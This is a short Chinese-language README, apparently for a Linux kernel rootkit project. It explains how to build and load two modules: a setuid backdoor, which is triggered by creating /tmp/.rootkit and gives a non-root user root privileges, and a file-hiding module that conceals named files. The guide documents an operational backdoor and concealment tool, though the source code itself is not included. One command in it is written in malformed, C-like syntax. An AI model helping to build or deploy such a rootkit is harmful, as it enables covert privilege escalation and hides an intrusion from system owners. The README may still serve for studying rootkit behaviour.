# Kernel Rootkit 


### 环境要求

```bash
# 检查内核版本
uname -r

# 安装必要的开发工具
sudo apt update
sudo apt install -y build-essential linux-headers-$(uname -r)

# 验证内核头文件
ls /lib/modules/$(uname -r)/build
```

### 编译和测试

```bash
# 1. 编译模块
make setuid_backdoor
make file_hide

# 编译成功后会生成 rootkit.ko 文件
ls -lh setuid_backdoor.ko

# 2. 查看模块信息
make info

# 3. 加载模块（需要 root）

insmod setuid_backdoor.ko
insmod file_hide.ko


# 测试
# 首先登陆非root账户，运行命令


id

# 验证当前用户非root
# 运行下面命令提权

mkdir("/tmp/.rootkit") 

# 再次运行
id
# 观察权限变化

# hide file模块会隐藏如下文件
	"secret",
	"hide_me"


# 4. 查看内核日志
make log
# 或直接使用 dmesg
dmesg -wH

# 5. 检查模块状态
make status
# 或使用 lsmod
lsmod | grep setuid_backdoor

# 6. 卸载模块

rmmod setuid_backdoor.ko
rmmod file_hide.ko

```

### 预期输出

加载模块后，使用 `dmesg` 应该看到：
```
[rootkit] Module loaded successfully
[rootkit] Kernel version: 5.15.0-161-generic
```





###  内核模块生命周期

```
insmod rootkit.ko  →  module_init()  →  模块运行
                                          ↓
rmmod rootkit      ←  module_exit()  ←   模块清理
```

---


### 查看详细日志

```bash
# 实时监控内核日志
sudo dmesg -wH

# 查看所有 rootkit 相关日志
dmesg | grep rootkit
```


